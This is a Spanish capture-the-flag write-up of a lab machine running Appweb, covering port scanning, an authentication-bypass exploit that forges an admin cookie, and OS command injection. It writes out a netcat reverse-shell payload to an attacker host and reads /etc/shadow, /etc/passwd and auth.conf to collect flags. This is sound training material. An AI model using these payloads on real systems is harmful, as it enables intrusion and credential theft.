
**IP objetivo:** `10.0.100.172`

## 1. Reconocimiento (Nmap)

Se realiza un escaneo de puertos, obteniendo la siguiente información:

![port](port.png)

Se revisa el servicio y la versión correspondientes al puerto encontrado:

**Comando:**
```bash
sudo nmap -sV -p 8080 <IP> -Pn
```

**Salida:**
```
PORT     STATE SERVICE    VERSION
8080/tcp open  http-proxy
```

Se identifica el servicio, aunque sin una versión específica, por lo que se procede a visitar la página web alojada en dicho puerto.

## 2. Enumeración web

Al visitar la página se encuentra lo siguiente:

![web_page](web_page.png)

En primera instancia podría pensarse en realizar fuzzing u otra técnica similar; sin embargo, al revisar la descripción del reto se identifican algunas palabras resaltadas en negritas:

![descripcion](descripcion.png)

> "Appweb embedthis"

## 3. Identificación y explotación de la vulnerabilidad

Al buscar este término, se confirma que corresponde a un proxy web, y al combinar la búsqueda con palabras clave como "bypass" o "exploit" se encuentran resultados prometedores. Uno de ellos destaca por proporcionar un exploit funcional para evadir el login sin necesidad de contraseña.

Se guarda el exploit en un archivo `.py` y se ejecuta de la siguiente manera:

**Comando:**
```bash
python2.7 bypass_appweb.py -t http://<IP>:8080/ -u admin
```

Parámetros utilizados:

- `-t`: objetivo (target)
- `-u`: usuario (se utiliza `admin` por defecto)

> [!note]
> Se utilizó Python 2.7, ya que al intentar ejecutar el script con Python 3 se produce un error.

Esto genera un nombre y valor de cookie que basta con introducir con ayuda de un editor de cookies (cualquiera de preferencia):

![cookie_edit](cookie_edit.png)

Se agrega la cookie y se recarga la página:

![page_login](page_login.png)

## 4. Acceso autenticado y primera flag

Con la sesión ya autenticada, aparece un botón que, al presionarse, despliega lo siguiente:

![not_found](not%20found.png)

Revisando la URL con más detalle, se identifica que una de las rutas está escrita correctamente mientras que la otra contiene una "f" en minúscula donde debería ir mayúscula. Al corregir esto, la página devuelve contenido distinto. Utilizando las herramientas de desarrollador del navegador, se encuentra lo siguiente en el HTML:

![developer_tools](developer_tools.png)

**Flag:** `ETSCTF_fefdff94b590ec066ce9faeb83536367`

## 5. Inyección de comandos y reverse shell

Observando la URL, surge la idea de probar un comando simple como `whoami` en uno de los parámetros. El resultado confirma la naturaleza de la vulnerabilidad:

![root](root.png)

Con esto se confirma que es posible ejecutar comandos del sistema, por lo que se intercepta una petición y se envía al Repeater de Burp Suite para preparar una reverse shell.

En el equipo atacante se pone a la escucha:

**Comando:**
```bash
sudo nc -lvnp 80
```

Y en el valor del parámetro vulnerable a inyección de comandos se coloca lo siguiente:

**Comando:**
```bash
nc 10.10.5.38 80 -e /bin/bash
```

Es importante codificar el payload en formato URL antes de enviarlo, para que la petición sea aceptada correctamente por el servidor.

Con esto se obtiene conexión a la máquina:

![demostracion](demostracion.png)

## 6. Post-explotación: búsqueda de flags

Ya dentro del sistema, se utiliza el siguiente comando para localizar todas las ocurrencias de la nomenclatura de las flags:

**Comando:**
```bash
grep -rli "ETSCTF" / --exclude-dir={proc,sys} 2>/dev/null
```

**Salida:**
```
/var/www/appweb/ETSCTF.cgi
/var/www/appweb/index.html
/var/www/appweb/ETSCTF.html
/etc/passwd
/etc/subgid
/etc/shadow
/etc/subuid
/etc/appweb/appweb.conf
/etc/appweb/auth.conf
/usr/local/lib/.sha512sum
/usr/local/sbin/healthcheck.sh
```

Antes de continuar, se regresa al directorio principal y se lista su contenido:

**Comando y salida:**
```
cd
ls
ETSCTF_561b6f0808ad686d42ce509deea6842e
```

**Flag (/root):** `ETSCTF_561b6f0808ad686d42ce509deea6842e`

Se continúa explorando los archivos localizados previamente:

**Comando y salida:**
```
cat /var/www/appweb/index.html
...
<!-- Optional JavaScript -->
<!-- So you know how to view source? ETSCTF_e0c266e6a47f381fc6dd85fa1dd00698 -->
<!-- jQuery first, then Popper.js, then Bootstrap JS -->
```

**Flag:** `ETSCTF_e0c266e6a47f381fc6dd85fa1dd00698`

**Comando y salida:**
```
cat /var/www/appweb/ETSCTF.html
<html><title>ETSCTF_65e564c397287234578390a2dc400023</title><body></body>
```

**Flag:** `ETSCTF_65e564c397287234578390a2dc400023`

**Comando y salida:**
```
cat /etc/passwd
...
ETSCTF:x:1000:65534:ETSCTF_0521825b7ffe6c3036d2208db5f96dba:/home/ETSCTF:/bin/bash
```

**Flag:** `ETSCTF_0521825b7ffe6c3036d2208db5f96dba`

**Comando y salida:**
```
cat /etc/shadow
...
ETSCTF:ETSCTF_2c66f9ae6e3e49515c818f8c971d9630:18211:0:99999:7:::
```

**Flag:** `ETSCTF_2c66f9ae6e3e49515c818f8c971d9630`

**Comando y salida:**
```
cat /etc/appweb/auth.conf
#
#   auth.conf - Authorization data
#

User admin 6b7ad4282342512cbd81226027532874 admin
User ETSCTF ETSCTF_a864477567452a0bf71c57e13cb68096 admin
```

**Flag:** `ETSCTF_a864477567452a0bf71c57e13cb68096`

Por último, se revisan las variables de entorno del sistema:

**Comando y salida:**
```
env
HTTP_HOST=10.0.100.172:8080
ETSCTF_FLAG=ETSCTF_b166f7955025564a16568ed41e7264e3
...
```

**Flag:** `ETSCTF_b166f7955025564a16568ed41e7264e3`

## 7. Resumen de flags

| Flag | Dónde se encontró |
|---|---|
| `ETSCTF_fefdff94b590ec066ce9faeb83536367` | HTML de la página tras corregir la ruta (herramientas de desarrollador) |
| `ETSCTF_561b6f0808ad686d42ce509deea6842e` | `/root` (listado del directorio) |
| `ETSCTF_e0c266e6a47f381fc6dd85fa1dd00698` | `/var/www/appweb/index.html` |
| `ETSCTF_65e564c397287234578390a2dc400023` | `/var/www/appweb/ETSCTF.html` |
| `ETSCTF_0521825b7ffe6c3036d2208db5f96dba` | `/etc/passwd` |
| `ETSCTF_2c66f9ae6e3e49515c818f8c971d9630` | `/etc/shadow` |
| `ETSCTF_a864477567452a0bf71c57e13cb68096` | `/etc/appweb/auth.conf` |
| `ETSCTF_b166f7955025564a16568ed41e7264e3` | Variables de entorno (`env`) |

## 8. Contexto de la vulnerabilidad

El punto de entrada es una falla de **bypass de autenticación** en Appweb/Embedthis, donde es posible forjar una cookie de sesión válida sin conocer ninguna credencial, otorgando acceso directo como administrador. Una vez dentro, una de las rutas de la aplicación resulta vulnerable a **inyección de comandos del sistema operativo**: el valor de un parámetro se concatena directamente a una llamada del sistema sin sanitización, lo que permite ejecutar comandos arbitrarios (confirmado con `whoami`) y, a partir de ahí, establecer una reverse shell completa hacia la máquina del atacante. En conjunto, ambas fallas —autenticación débil y falta de validación de entradas— permiten pasar de un acceso anónimo a ejecución remota de comandos con control total del sistema.

## Recursos

- https://ssd-disclosure.com/ssd-advisory-appweb-authentication-bypass-digest-and-forms/
